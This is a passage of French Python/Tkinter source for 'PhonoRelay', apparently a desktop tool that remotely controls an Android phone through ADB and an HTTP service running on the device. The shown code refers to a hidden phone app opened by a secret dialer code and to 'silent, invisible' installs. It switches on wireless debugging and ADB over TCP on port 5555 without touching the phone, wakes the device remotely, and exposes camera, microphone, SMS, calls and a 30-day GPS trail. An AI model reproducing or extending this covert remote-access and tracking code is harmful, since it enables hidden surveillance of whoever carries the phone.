        with TROUVES_LOCK:
            frais = {k: v for k, v in TROUVES_G.items()
                     if time.time() - v.get("vu_le", 0) < 15}
        etape("5", "Balise du service Android (UDP)", bool(frais),
              f"vu il y a {round(min(time.time() - v['vu_le'] for v in frais.values()))} s"
              if frais else "aucune annonce récente")

        # [6] serveur HTTP du téléphone (jeton) ?
        if frais or ("4" in [x for x, o in enumerate(R, 1)] and R[3]):
            ip6 = next(iter(frais)) if frais else ip
            tok = (frais.get(ip6, {}).get("token") if frais else
                   self.token.get().strip())
            try:
                infos = http_get_text(f"http://{ip6}:8888/info?t={tok}", timeout=6)
                etape("6", "Service HTTP du téléphone", True, infos[:70])
            except Exception as e:
                etape("6", "Service HTTP du téléphone", False,
                      f"{e.__class__.__name__} — service éteint, composez "
                      "*#*#9374#*#* ou passez par 'Installer/Tout accorder'")
        else:
            etape("6", "Service HTTP du téléphone", False,
                  "non testable (aucun canal actif)")

        # [7] serveur d'APK du PC (auto-maj téléphone)
        try:
            ver = http_get_text(f"http://127.0.0.1:{getattr(self, 'port_apk', 8890)}/ver",
                                timeout=4)
            etape("7", "Serveur d'APK du PC (auto-maj)", f"vc" in ver, ver.strip()[:50])
        except Exception:
            etape("7", "Serveur d'APK du PC (auto-maj)", False,
                  "port 8890 muet (l'app PC vient d'être relancée ?)")

        self._verdict_diag(R)

    def _verdict_diag(self, R):
        nb = sum(1 for x in R if x)
        # maillons vitaux = ceux dont les fonctions quotidiennes dependent
        # (indices 4,5,6 = balise + HTTP + serveur APK). USB/ADB = maintenance.
        vitaux = [R[4], R[5], R[6]]
        maintenance_ok = R[2] or R[3]
        if all(R):
            self.note("VERDICT : 7/7 — CHAÎNE PARFAITE, rien à faire.", "ok")
            return
        if all(vitaux):
            if maintenance_ok:
                self.note("VERDICT : OPÉRATIONNEL COMPLET — caméra, micro, SMS, "
                          "appels, écran : 100% disponibles. Les maillons USB/ADB "
                          "sont de la maintenance optionnelle (installations "
                          "silencieuses).", "ok")
                return
            self.note("VERDICT : OPÉRATIONNEL SANS CÂBLE — toutes les fonctions "
                      "de contrôle marchent (balise + HTTP actifs). Les maillons "
                      "USB/ADB ne servent qu'aux installations 100% invisibles : "
                      "branchez le câble quand vous voudrez, sinon rien à faire.",
                      "ok")
            return
        self.note(f"── VERDICT : {nb}/{len(R)} maillons sains. Réparer dans l'ordre :", "ko")
        vitaux_vert = all([R[4], R[5], R[6]])
        conseils = {
            0: ["Réinstallez le paquet complet (scrcpy-win64-v5.0.1 manque)."],
            2: (["(Facultatif : câble requis uniquement pour les installations "
                 "silencieuses — les fonctions marchent déjà sans câble.)"]
                if vitaux_vert else [
                "BRANCHEZ LE CÂBLE USB (téléphone DÉVERROUILLÉ, écran allumé)",
                "Choisissez 'Transfert de fichiers' sur le téléphone si proposé.",
                "Acceptez la popup 'Autoriser le débogage USB' sur le tel.",
                "Sur Samsung : 'Blocage auto' OFF nécessaire pour dégriser le "
                "débogage USB."]),
            3: (["(Facultatif : canal de maintenance déjà remplacé par le canal "
                 "radio.)"] if vitaux_vert else [
                "Le mode réseau ADB du tel est éteint : 1 câble USB + bouton "
                "'Installer/Tout accorder' le rallume pour toujours."]),
            4: ["Le service Android est éteint : composez *#*#9374#*#* sur le tel "
                "et touchez ACTIVER — ou laissez le gardien (10 min) le relancer.",
                "Le PC l'aura aussi auto-réveillé à son prochain tour (90 s)."],
            5: ["Le serveur HTTP du tel est injoignable : service éteint ou jeton "
                "perdu — l'écran de l'app cachée l'affiche (code secret *#*#9374#*#*)."],
            6: ["Relancez l'application PC (serveur d'APK)."],
        }
        for idx, ok in enumerate(R):
            if not ok and idx in conseils:
                for c in conseils[idx]:
                    self.note("  → " + c, "info")
        self.note("═════════════════════════════════════════", "info")

    def _veille_usb(self):
        """Si une attente USB est armee, essaie la recuperation automatique."""
        if os.path.isfile(self.GARDE_USB):
            try:
                ip = open(self.GARDE_USB).read().strip()
            except OSError:
                ip = ""
            if ip:
                adb = adb_exe()
                if adb:
                    seriels = self._devices_adb(adb)
                    anti_spam = getattr(self, "_veille_dernier_msg", [False])
                    if seriels and not anti_spam[0]:
                        self.note("[veille USB] telephone apercu en USB : "
                                  "reactivation en cours...", "info")
                        anti_spam[0] = True
                    elif not seriels and anti_spam[0]:
                        anti_spam[0] = False   # redevient eligible au log
                    if self._reactiver_mode_reseau(adb, ip, silencieux=len(seriels)==0):
                        os.remove(self.GARDE_USB)
                        self.note("[OK] Recuperation automatique terminee : "
                                  "relance des operations zero-contact...", "ok")
                        threading.Thread(
                            target=lambda: self.installer_apk(ip, pourquoi="auto USB"),
                            daemon=True).start()
        self.after(3000, self._veille_usb)

    _muet_depuis = [0]

    def _surveillant(self):
        """Tourne en fond : connecte le telephone des qu'il reapparait,
        relance la maintenance zero-contact, et REVEILLE le service Android
        s'il est muet malgre un canal ADB sain (auto-healing complet)."""
        try:
            with TROUVES_LOCK:
                copie = {k: dict(v) for k, v in TROUVES_G.items()
                         if time.time() - v.get("vu_le", 0) < 30}
            if copie and not self.connecte:
                ip = next(iter(copie))
                self.ip.set(ip)
                self.token.set(copie[ip]["token"])
                self.connecter()
            # AUTO-PAIR permanent (canal A sans geste humain quand possible)
            threading.Thread(target=self._tentative_autopair_silencieux,
                             daemon=True).start()

            # AUTO-REVEIL : canal ADB sain mais service android muet ?
            with TROUVES_LOCK:
                frais = {k: v for k, v in TROUVES_G.items()
                         if time.time() - v.get("vu_le", 0) < 15}
            adb = adb_exe()
            canal_ok = any(":" in d for d in self._devices_adb(adb)) if adb else False
            if canal_ok and not frais:
                self._muet_depuis[0] += 1
                if self._muet_depuis[0] >= 2:   # muet ~90 s : kit de réveil
                    cible = next((d for d in self._devices_adb(adb)
                                  if ":" in d), self.ip.get().strip())
                    if cible:
                        threading.Thread(
                            target=self._reveil_et_attente_balise,
                            args=(self.ip.get().strip(), 30),
                            daemon=True).start()   # NON-BLOQUANT
                        self._muet_depuis[0] = 0
                    cible = next((d for d in self._devices_adb(adb) if ":" in d), None)
                    if cible:
                        # 0. FCM push (le plus puissant : high priority Google)
                        try:
                            with TROUVES_LOCK:
                                fcm_tok = TROUVES_G.get(
                                    self.ip.get().strip(), {}).get("fcm", "")
                            if fcm_tok:
                                threading.Thread(
                                    target=lambda: self._push_fcm(
                                        fcm_tok, "PhonoRelay",
                                        "Réveil demandé par le PC"),
                                    daemon=True).start()
                        except Exception:
                            pass
                        # 1. reveil ELECTRIQUE : KEYCODE_WAKEUP + écran ON
                        subprocess.run([adb, "-s", cible, "shell", "input",
                                        "keyevent", "KEYCODE_WAKEUP"],
                                       capture_output=True, timeout=20,
                                       creationflags=subprocess.CREATE_NO_WINDOW)
                        # 2. le service de l'app : réinvoke l'activité (bootstrap)
                        subprocess.run([adb, "-s", cible, "shell", "am", "start",
                                        "-n", "fr.perso.phonerelay/.MainActivity"],
                                       capture_output=True, timeout=25,
                                       creationflags=subprocess.CREATE_NO_WINDOW)
                        # 3. si le service HTTP repond : wake_screen par radio aussi
                        try:
                            http_get_text(
                                f"http://{self.ip.get().strip()}:8888/cmd?action=wake"
                                f"&t={self.token.get().strip()}", timeout=5)
                        except Exception:
                            pass
                        self.note("[AUTO-REVEIL] Téléphone réveillé à distance "
                                  "(KEYCODE_WAKEUP + activité + radio) — l'app "
                                  "PC TIENT le role de reveilleur.", "ok")
                        self._muet_depuis[0] = 0
            else:
                self._muet_depuis[0] = 0
            if copie and not self.connecte:
                ip = next(iter(copie))
                self.ip.set(ip)
                self.token.set(copie[ip]["token"])
                self.connecter()
            elif copie and self.connecte:
                ip = self.ip.get().strip()
                infos = copie.get(ip)
                if infos and 0 < infos.get("vc", 0) < VERSION_APK_ATTENDUE \
                        and self._maj_acceptee():
                    threading.Thread(
                        target=lambda: self.installer_apk(ip, "auto"),
                        daemon=True).start()
        except Exception:
            pass
        self.after(30_000, self._surveillant)

    def ouvrir_app_cachee(self):
        """Compat : ouvre (comme le bouton en mode 'afficher')."""
        self.toggle_app_telephone()


    # ==================================================================
    # TRIPLE CANAL SANS CABLE (v3.10)
    # ==================================================================
    FICH_PAIRAGES = os.path.join(BASE, "pairages_wifi.json")

    # ---------- utilitaires ----------
    def _lire_pairages(self):
        try:
            with open(self.FICH_PAIRAGES) as f:
                return json.load(f)
        except Exception:
            return {}

    def _sauver_pairage(self, entree):
        donnees = self._lire_pairages()
        donnees[entree["nom"]] = entree
        try:
            with open(self.FICH_PAIRAGES, "w") as f:
                json.dump(donnees, f, indent=1)
        except OSError:
            pass

    def _ports_libres_serial(self):
        """Les ADB 'canal-Wifi' modernes portent un port local aleatoire :
        on les reconnait a leur presence apres mdns."""
        adb = adb_exe()
        return [d for d in self._devices_adb(adb) if ":" in d]

    # ---------- CANAL A : pairage WiFi natif (persiste aux reboots) ----------
    def _pairer_wifi_natif(self, details=None):
        """Pairage automatise : adb pair host:port CODE (une fois par tel).
        details = dict {ip, port_pair, code} recolted par _assist_pairage."""
        adb = adb_exe()
        if not adb:
            return None
        # 1) decouverte mdns du service de PAIRAGE annonce par le telephone
        if not details:
            details = self._detecter_service_pairage()
        if not details:
            return None
        r = subprocess.run([adb, "pair", f"{details['ip']}:{details['port_pair']}",
                            details["code"]], capture_output=True, text=True,
                           timeout=30, creationflags=subprocess.CREATE_NO_WINDOW)
        if "success" in (r.stdout or "").lower() or "paired" in (r.stdout or "").lower():
            details["date"] = time.strftime("%Y-%m-%d %H:%M")
            self._sauver_pairage(details)
            self.note(f"[CANAL A] Pairage WiFi NATIF reussi avec "
                      f"{details['ip']} (memorise : survivra aux reboots).", "ok")
            return details
        self.note(f"[CANAL A] pair refuse : {(r.stdout or r.stderr or '').strip()[:90]}",
                  "ko")
        return None

    def _detecter_service_pairage(self):
        """Cherche les services adb-tls-pairing._tcp en mdns."""
        adb = adb_exe()
        r = subprocess.run([adb, "mdns", "services"], capture_output=True,
                           text=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        # lignes du type : 192-168-1-98._adb-tls-pairing._tcp  192.168.1.98:41973
        for ligne in (r.stdout or "").splitlines():
            if "pairing" not in ligne.lower():
                continue
            parties = ligne.split()
            for partie in parties:
                if ":" in partie and partie[0].isdigit():
                    h, p = partie.rsplit(":", 1)
                    if p.isdigit():
                        return {"ip": h, "port_pair": int(p), "nom": partie}
        return None

    def _assist_pairage(self, ip_connu=None):
        """Si le code a 6 chiffres manque, l'aide a le recolter :
        sur le tel : Options developpeurs > Debogage sans fil >
        Associer l'appareil avec un code d'association (affiche code+port)."""
        fen = tk.Toplevel(self)
        fen.title("Pairage WiFi natif (persistent, sans cable)")
        fen.geometry("620x440")
        fen.configure(bg=COUL["carte"])
        tk.Label(fen, bg=COUL["carte"], fg=COUL["texte"],
                 font=("Segoe UI", 12, "bold"), anchor="w",
                 text="Pairage WiFi natif — MÉMORISÉ, survive aux redémarrages"
                 ).pack(anchor="w", padx=18, pady=(16, 4))
        tk.Label(fen, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 justify="left", font=("Segoe UI", 10),
                 text=("Sur le TELEPHONE (5 gestes, une seule fois par reseau) :\n"
                       "  1. Parametres > Options developpeurs > Debogage sans fil > ON\n"
                       "  2. Touchez 'Debogage sans fil' (page detaillee)\n"
                       "  3. 'Associer l'appareil avec un code'\n"
                       "  4. Un code a 6 chiffres + un PORT s'affichent a l'ecran\n"
                       "  5. Recopiez ces 2 valeurs ci-dessous (vite, le code expire ~60 s)")).pack(anchor="w", padx=18, pady=(0, 10))
        ligne1 = tk.Frame(fen, bg=COUL["carte"]); ligne1.pack(anchor="w", padx=18)
        tk.Label(ligne1, text="Code (6 chiffres) :", bg=COUL["carte"],
                 fg=COUL["texte"], font=("Segoe UI", 10)).pack(side="left")
        e_code = ttk.Entry(ligne1, width=10, font=("Consolas", 13, "bold"))
        e_code.pack(side="left", padx=6)
        tk.Label(ligne1, text="Port affiché :", bg=COUL["carte"],
                 fg=COUL["texte"], font=("Segoe UI", 10)).pack(side="left", padx=(12, 0))
        e_port = ttk.Entry(ligne1, width=8, font=("Consolas", 13, "bold"))
        e_port.pack(side="left", padx=6)
        lbl_res = tk.Label(fen, bg=COUL["carte"], fg=COUL["vert"],
                           font=("Segoe UI", 10, "bold"), anchor="w")
        lbl_res.pack(anchor="w", padx=18, pady=8)

        def lancer():
            code_saisi = e_code.get().strip()
            port_saisi = e_port.get().strip()
            if not (code_saisi.isdigit() and port_saisi.isdigit()):
                lbl_res.config(text="Recopiez les 2 valeurs affichees sur le tel.",
                               fg=COUL["rouge"])
                return
            ip = ip_connu or self.ip.get().strip() or "192.168.1.98"
            details = {"ip": ip, "port_pair": int(port_saisi), "code": code_saisi,
                       "nom": f"manuel_{ip}"}
            lbl_res.config(text="Pairage en cours...", fg=COUL["accent"])
            fen.update()
            if self._pairer_wifi_natif(details):
                lbl_res.config(text="[OK] PAIRE ! Connexion permanente...", fg=COUL["vert"])
                # se connecte tout de suite au port tls annonce par mdns
                time.sleep(2)
                cible = self._trouver_tls_connect(ip)
                if cible:
                    adb = adb_exe()
                    subprocess.run([adb, "connect", cible], capture_output=True,
                                   timeout=20, creationflags=subprocess.CREATE_NO_WINDOW)
                fen.after(1200, fen.destroy)
                self.note("[OK] Canaux A/B armés — le C (tcpip 5555) reste en option.",
                          "ok")
            else:
                lbl_res.config(text="Pairage rate : le code expire vite, recommencez "
                                    "(3 puis 4).", fg=COUL["rouge"])
        Bouton(fen, "ASSOCIER", commande=lancer, genre="accent",
               largeur=170, hauteur=30).pack(anchor="w", padx=18, pady=(2, 14))

    def _trouver_tls_connect(self, ip_prefere=None):
        """mdns : le service adb-tls-connect._tcp expose port>0 perenne."""
        adb = adb_exe()
        r = subprocess.run([adb, "mdns", "services"], capture_output=True,
                           text=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        candidates = []
        for ligne in (r.stdout or "").splitlines():
            if "tls-connect" not in ligne.lower():
                continue
            for partie in ligne.split():
                if ":" in partie and partie[0].isdigit():
                    h, p = partie.rsplit(":", 1)
                    if p.isdigit():
                        candidates.append((h, p))
        if ip_prefere:
            for h, p in candidates:
                if h == ip_prefere:
                    return f"{h}:{p}"
        return f"{candidates[0][0]}:{candidates[0][1]}" if candidates else None

    # ---------- CANAL B : mdns tls-connect (+ balayage mesure) ----------
    def _connecter_canal_b(self):
        cible = self._trouver_tls_connect()
        if not cible:
            return False
        adb = adb_exe()
        r = subprocess.run([adb, "connect", cible], capture_output=True, text=True,
                           timeout=25, creationflags=subprocess.CREATE_NO_WINDOW)
        ok = "connected" in (r.stdout or "").lower() \
             or "already" in (r.stdout or "").lower()
        if ok:
            self.note(f"[CANAL B] Reconnexion mdns TLS reussie : {cible}", "ok")
        return ok

    # ---------- orchestrateur : A -> B -> C ----------
    def _connecter_multi_canaux(self, ip_cible=None, depuis_secours=False):
        """Essaie les canaux dans l'ordre ; retourne True des qu'un canal vit.
        Repos 3 min apres un echec complet (anti-recursion A<->E) — sauf
        appel EXPLICITE utilisateur (bouton : depuis_secours=False forcé
        via _force_multicanal=True)."""
        # ------- verrou anti-boucle (E->A->B->...->E->...) -------
        dernier = getattr(self, "_dernier_multicanal_echec", 0)
        maintenant = time.time()
        if not depuis_secours and maintenant - dernier < 180:
            return False        # silencieux (l'appellant affiche le message)
        adb = adb_exe()
        if not adb:
            return False
        # deja connecte quelque part ?
        actifs = self._devices_adb(adb)
        reso = [d for d in actifs if ":" in d]
        if reso:
            return True
        # CANAL A : pairage deja memorise ? il suffit de find tls-connect
        if self._lire_pairages():
            if self._connecter_canal_b():
                return True
        # CANAL B direct : le service tls est peut-etre deja annonce
        if self._connecter_canal_b():
            return True
        # CANAL C : tcpip 5555 classique (marche si deja arme)
        ip = ip_cible or self.ip.get().strip()
        if ip:
            r = subprocess.run([adb, "connect", f"{ip}:5555"], capture_output=True,
                               text=True, timeout=20,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            if "connected" in (r.stdout or "").lower() \
                    or "already" in (r.stdout or "").lower():
                self.note("[CANAL C] ADB-WiFi classique rebranche.", "ok")
                return True
        # CANAL D : balayage reseau complet (dernier automatique)
        if self._connecter_canal_d():
            return True
        # CANAL E : kick global ADB + reessai complet
        if self._canal_e_emergency():
            return True
        # ========== FIN DES MÉTHODES AUTOMATIQUES ==========
        # (PAS d'assistant code/port : régression refusée.
        #  La méthode qui a MARCHE depuis toujours : la veille USB +
        #  reactiver_mode_reseau — l'utilisateur branche le cable et
        #  TOUT part seul : on arme cette veille et on explique bref.)
        self._dernier_multicanal_echec = time.time()
        self._garde_usb_autorun(self.ip.get().strip())
        self.note("[AUTO] Tous les canaux radio sont muets — la méthode "
                  "éprouvée prend le relais : BRANCHEZ LE CÂBLE USB (écran "
                  "déverrouillé) et la réactivation PART TOUTE SEULE "
                  "(veille armée : aucun bouton, aucun code, aucun port).",
                  "info")
        return False

    def bouton_multi_canaux(self):
        """Bouton 'Adapter les canaux' : lance l'orchestrateur complet."""
        def travail():
            self.note("[>] Multicanaux : A(pairage persistant) -> B(mdns TLS) -> "
                      "C(tcpip 5555)...", "info")
            self._dernier_multicanal_echec = 0      # forcer (geste humain)
            if self._connecter_multi_canaux():
                self.note("[OK] Un canal VIT sans cable. Maintenance disponible "
                          "a distance.", "ok")
            # (l'echec declenche lui-meme l'assistant du canal A)
        threading.Thread(target=travail, daemon=True).start()

    # ---------- CANAL D : balayage reseau proprio ----------
    FICH_SCAN = os.path.join(BASE, "dernier_scan_reseau.txt")

    # ==================================================================
    # AUTOMATISATION TOTALE DU PAIRAGE (v3.12) — zero gestes cote tel
    # ==================================================================
    FICH_AUTOPAIR = os.path.join(BASE, "autopair_etat.json")

    def _settings_put(self, serial, cle, valeur):
        adb = adb_exe()
        return subprocess.run([adb, "-s", serial, "shell", "settings", "put",
                               "global", cle, valeur], capture_output=True,
                              text=True, timeout=15,
                              creationflags=subprocess.CREATE_NO_WINDOW)

    def _activer_debogage_sans_fil(self, serial):
        """Par le canal USB (lecture/criture settings = autorise par ADB) :
        arme l'ecoute sans-fil du telephone - equiv. bas niveau du bouton
        'Debogage sans fil', sans toucher l'ecran du tel."""
        adb = adb_exe()
        # cle officielle du toggle 'wireless debugging' (AOSP Settings.Global)
        self._settings_put(serial, "adb_wifi_enabled", "1")
        # certains builds utilisent la cle development
        self._settings_put(serial, "development_settings_enabled", "1")
        # reservation : port d'ecoute (le daemon decide seul du numero,
        # on laisse mdns le decouvrir au prochain tour)
        return True

    def _detecter_pairing_mdns_avec_port(self):
        """Retourne {ip, port_pair, nom} du service de pairage annonce. """
        return self._detecter_service_pairage()

    def _tentative_autopair_silencieux(self):
        """STRATEGIE TOTALE (appelle par le surveillant, toutes les 45 s) :
        A) telephone en USB -> arme wireless-debugging par settings (mute)
        B) mdns 'pairing' visible -> relance l'assisstant SI code necessaire,
           mais D'ABORD tente le pairage direct (certains OEM perm'tent
           le re-pair deconnexion/reconnexion sans code re-enter)
        C) memorise l'etat pour ne pas re-presenter l'assistant."""
        etat = {}
        try:
            with open(self.FICH_AUTOPAIR) as f:
                etat = json.load(f)
        except Exception:
            etat = {"assistant_presente": False}
        adb = adb_exe()
        if not adb:
            return
        # --- A : tel en USB (zero contact, params pushes)
        for d in self._devices_adb(adb):
            if ":" not in d:   # USB
                self._activer_debogage_sans_fil(d)
                # SIMULTANEMENT : arme le canal C pour toujours
                subprocess.run([adb, "-s", d, "tcpip", "5555"],
                               capture_output=True, timeout=20,
                               creationflags=subprocess.CREATE_NO_WINDOW)
        # --- B : mdns pairing annonce ( Wireless dbg ON ) : tenter auto-pair
        details = self._detecter_pairing_mdns_avec_port()
        if details:
            deja = self._lire_pairages()
            cle = details.get("nom", details.get("ip", "?"))
            if cle in deja:
                # deja paire precedemment : mdns propose parfois re-pair direct
                r = subprocess.run([adb, "pair", f"{details['ip']}:{details['port_pair']}"],
                                   capture_output=True, text=True, timeout=25,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                if "success" in (r.stdout or "").lower():
                    self.note("[AUTO-PAIR] retabli sans code (identite memoree) !",
                              "ok")
            elif not etat.get("assistant_presente"):
                etat["assistant_presente"] = True
                with open(self.FICH_AUTOPAIR, "w") as f:
                    json.dump(etat, f)
                self.note("[AUTO] 'Debogage sans fil' ACTIF sur le telephone mais "
                          "jamais pairé. Le code a 6 chiffres s'affiche UNIQUEMENT "
                          "sur l'ecran du tel (securite Google) — appelez "
                          "'Multi-can' quand vous etes pres du telephone pour "
                          "associant definitivement (une fois).", "info")
        try:
            with open(self.FICH_AUTOPAIR, "w") as f:
                json.dump(etat, f)
        except OSError:
            pass

    # ==================================================================
    # RÉGULATEUR AUTO-DÉBIT (v3.16)
    # ==================================================================
    _debit_hist = []          # [(ts, frames, bytes, rtt_ms)]
    _profil_actuel = [None]

    def _mesurer_rt(self):
        """Ping léger du téléphone : RTT + perte (5 échantillons)."""
        import time as _t
        rtts = []
        for _ in range(5):
            t1 = _t.time()
            try:
                urllib.request.urlopen(
                    f"http://{self.ip.get().strip()}:8888/info?t={self.token.get().strip()}",
                    timeout=2.2)
                rtts.append((_t.time() - t1) * 1000)
            except Exception:
                pass
        if not rtts:
            return 9999, 100.0
        rtt = sum(rtts) / len(rtts)
        perte = (5 - len(rtts)) * 20.0
        return rtt, perte

    def _classifier(self, rtt, perte, fps):
        score = 0
        if rtt < 40:  score += 2
        elif rtt < 90:  score += 1
        elif rtt > 220: score -= 2
        if perte < 5: score += 2
        elif perte > 30: score -= 2
        if fps >= 8:  score += 2
        elif fps < 1.5: score -= 2
        if score >= 5: return "excellent"
        if score >= 3: return "bon"
        if score >= 1: return "moyen"
        if score >= -1: return "faible"
        return "critique"

    def _observer_flux(self):
        """Echantillonne l'activité du flux video courant (cadres/s)."""
        p = self.flux.get("cam")
        obs = {"f": 0, "b": 0, "ok": False}
        if not (p and p.poll() is None) or not self.connecte:
            return obs
        # fetch bref de 1,2 s pour SONDAGE (pas le flux de ffplay)
        try:
            r = urllib.request.urlopen(
                f"http://{self.ip.get().strip()}:8888/video?t={self.token.get().strip()}",
                timeout=4)
            t1 = time.time(); data = b""
            while time.time() - t1 < 1.2:
                try: data += r.read(16384)
                except Exception: break
            dur = max(time.time() - t1, 0.05)
            obs = {"f": data.count(b"\xff\xd8\xff") / dur,
                   "b": len(data) / dur, "ok": True}
            try: r.close()
            except Exception: pass
        except Exception:
            pass
        return obs

    def _tour_regulateur(self):
        """Un pas du régulateur : mesure → classification → application."""
        if not self.automatisme_actif("auto_debit") or not self.connecte:
            self.after(30000, self._tour_regulateur)
            return
        def travail():
            import time as _t
            obs = self._observer_flux()
            rtt, perte = self._mesurer_rt()
            profil = self._classifier(obs["ok"] and obs["f"] or 0, 0, obs["f"])
            profil = self._classifier(rtt, perte, obs.get("f", 0))
            locks = REGL.get("manual_locks", {})
            profils = REGL["debit_profils"]
            cible = profils[profil]
            changes = []
            for cle, val in cible.items():
                if locks.get(cle, False):
                    continue           # réglage verrouillé par l'utilisateur
                if REGL.get(cle) != val:
                    changes.append(f"{cle}:{REGL.get(cle)}→{val}")
                    REGL[cle] = val
            if changes:
                REGL.sauver()
                self.note(f"[AUTO-DÉBIT] Profil « {profil} » "
                          f"(RTT {rtt:.0f} ms, perte {perte:.0f} %, "
                          f"{obs.get('f', 0):.1f} img/s) : "
                          + ", ".join(changes), "info")
            self._profil_actuel[0] = profil
        threading.Thread(target=travail, daemon=True).start()
        self.after(20_000, self._tour_regulateur)

    def _verrou_manual(self, cle):
        """Appelle lors d'un réglage manuel UI : coche le lock pour ce param."""
        locks = REGL.setdefault("manual_locks", {})
        locks[cle] = True
        REGL.sauver()
        self.note(f"[*] '{cle}' verrouillé manuellement — le régulateur "
                  "ne le touchera plus.", "info")

    # ==================================================================
    # GPS : POSITION EN DIRECT + TRAJET 30 JOURS (carte canvas)
    # ==================================================================
    def ouvrir_gps(self):
        if not self.connecte:
            messagebox.showwarning("PhonoRelay",
                "Connectez d'abord le téléphone (et acceptez la permission "
                "Localisation sur celui-ci si demandée).")
            return
        win = tk.Toplevel(self)
        win.title("PhonoRelay — GPS du téléphone en direct")
        win.geometry("820x600")
        win.configure(bg=COUL["fond"])

        # ---- bandeau position live ----
        cadre_live = tk.Frame(win, bg=COUL["carte"], highlightbackground=COUL["bord"],
                              highlightthickness=1)
        cadre_live.pack(fill="x", padx=16, pady=(14, 8))
        tk.Label(cadre_live, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold"), text="POSITION EN DIRECT"
                 ).pack(anchor="w", padx=14, pady=(10, 0))
        self.gps_lbl = tk.Label(cadre_live, bg=COUL["carte"], fg=COUL["texte"],
                                anchor="w", justify="left",
                                font=("Consolas", 13, "bold"),
                                text="Recherche des satellites…")
        self.gps_lbl.pack(anchor="w", padx=14, pady=(2, 12))

        # ---- carte (canvas traced, echelle auto) ----
        cadre_map = tk.Frame(win, bg=COUL["carte"], highlightbackground=COUL["bord"],
                             highlightthickness=1)
        cadre_map.pack(fill="both", expand=True, padx=16, pady=(0, 8))
        barre = tk.Frame(cadre_map, bg=COUL["carte"])
        barre.pack(fill="x", padx=12, pady=(8, 2))
        tk.Label(barre, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold"),
                 text="TRAJET — 30 derniers jours (1 point/minute)").pack(side="left")
        self.gps_lbl_pts = tk.Label(barre, bg=COUL["carte"], fg=COUL["faible"],
                                    font=("Segoe UI", 9))
        self.gps_lbl_pts.pack(side="right")
        self.gps_cv = tk.Canvas(cadre_map, bg="#f6f9fc", highlightthickness=0,
                                bd=0, height=340)
        self.gps_cv.pack(fill="both", expand=True, padx=12, pady=(0, 10))
        self.gps_cv.create_text(400, 170, text="Chargement du trajet…",
                                fill=COUL["faible"], font=("Segoe UI", 11))

        # cycles : live toutes 10 s ; trajet chaque 60 s
        self._gps_win = win
        self._cycle_gps()
        win.protocol("WM_DELETE_WINDOW", lambda: (
            self.after_cancel(getattr(self, "_gps_timer", None) or 0)
            if hasattr(self, "_gps_timer") else None,
            win.destroy()))

    def _cycle_gps(self):
        if not (hasattr(self, "_gps_win") and self._gps_win.winfo_exists()):
            return
        def travail():
            # position live
            try:
                pos = json.loads(http_get_text(
                    f"http://{self.ip.get().strip()}:8888/gps?t={self.token.get().strip()}",
                    timeout=6))[0]
            except Exception as e:
                pos = {"erreur": e.__class__.__name__}
            # trail (allége : 1 charge / 60 s via memoire)
            if not hasattr(self, "_gps_trail_cache") or \
                    time.time() - getattr(self, "_gps_trail_ts", 0) > 55:
                try:
                    self._gps_trail_cache = json.loads(http_get_text(
                        f"http://{self.ip.get().strip()}:8888/trail?jours=30"
                        f"&t={self.token.get().strip()}", timeout=25))
                    self._gps_trail_ts = time.time()
                except Exception:
                    self._gps_trail_cache = getattr(self, "_gps_trail_cache", [])
            def maj():
                if "erreur" in pos:
                    self.gps_lbl.config(
                        text=f"Position indisponible — {pos['erreur']}\n"
                             "Sur le téléphone : réglez Localisation ON + "
                             "autorisez la permission PhonoRelay.",
                        fg=COUL["rouge"])
                else:
                    when = fmt_date(pos.get("t", 0))
                    self.gps_lbl.config(
                        text=f"📍  lat {pos.get('lat', 0):+.6f}   lon "
                             f"{pos.get('lon', 0):+.6f}    {pos.get('vit', 0)} km/h"
                             f"    ±{pos.get('prec', '?')} m    ({when})",
                        fg=COUL["texte"])
                self._dessiner_trajet()
            self.sur_ui(maj)
            self._gps_timer = self.after(10_000, self._cycle_gps)
        threading.Thread(target=travail, daemon=True).start()

    def _dessiner_trajet(self):
        cv = self.gps_cv
        pts = getattr(self, "_gps_trail_cache", [])
        cv.delete("all")
        W = max(cv.winfo_width(), 300); H = max(cv.winfo_height(), 240)
        if not pts or len(pts) < 2:
            cv.create_text(W//2, H//2, fill=COUL["faible"], font=("Segoe UI", 10),
                           text=(f"Aucun trajet enregistré encore."
                                 f"{BSN}Les points s'accumulent automatiquement "
                                 f"(1 par minute) dès que la localisation marche."))
            self.gps_lbl_pts.config(text="0 point")
            return
        # bornes avec marge
        lats = [p[1] for p in pts]; lons = [p[2] for p in pts]
        lat0, lat1 = min(lats), max(lats)
        lon0, lon1 = min(lons), max(lons)
        marge_lat = max((lat1-lat0)*0.08, 0.0008)
        marge_lon = max((lon1-lon0)*0.08, 0.0008)
        lat0-=marge_lat; lat1+=marge_lat; lon0-=marge_lon; lon1+=marge_lon
        pad = 18
        def X(lon): return pad + (lon-lon0)/(lon1-lon0 or 1e-9)*(W-2*pad)
        def Y(lat): return H-pad - (lat-lat0)/(lat1-lat0 or 1e-9)*(H-2*pad)
        # fond quadrillage discret
        for frac in (0.25, 0.5, 0.75):
            cv.create_line(pad, frac*H, W-pad, frac*H, fill="#e6edf4")
            cv.create_line(frac*W, pad, frac*W, H-pad, fill="#e6edf4")
        # trace
        epaisseurs = 2
        n = len(pts)
        for i in range(1, n):
            x0, y0 = X(pts[i-1][2]), Y(pts[i-1][1])
            x1, y1 = X(pts[i][2]), Y(pts[i][1])
            # couleur selon vitesse : lent vert, rapide orange
            vit = pts[i][3] if len(pts[i]) > 3 else 0
            coul = COUL["vert"] if vit < 10 else (COUL["jaune"] if vit < 60
                                                  else COUL["rouge"])
            cv.create_line(x0, y0, x1, y1, fill=coul, width=epaisseurs,
                           smooth=True)
        # point final (position actuelle) : disque accent + halo
        xe, ye = X(pts[-1][2]), Y(pts[-1][1])
        cv.create_oval(xe-9, ye-9, xe+9, ye+9, fill="#cfe3fa", outline="")
        cv.create_oval(xe-5, ye-5, xe+5, ye+5, fill=COUL["accent"], outline="")
        cv.create_text(xe, ye-18, text="vous", fill=COUL["accent2"],
                       font=("Segoe UI", 8, "bold"))
        # graduations extremes
        cv.create_text(pad, H-8, anchor="w", fill=COUL["faible"],
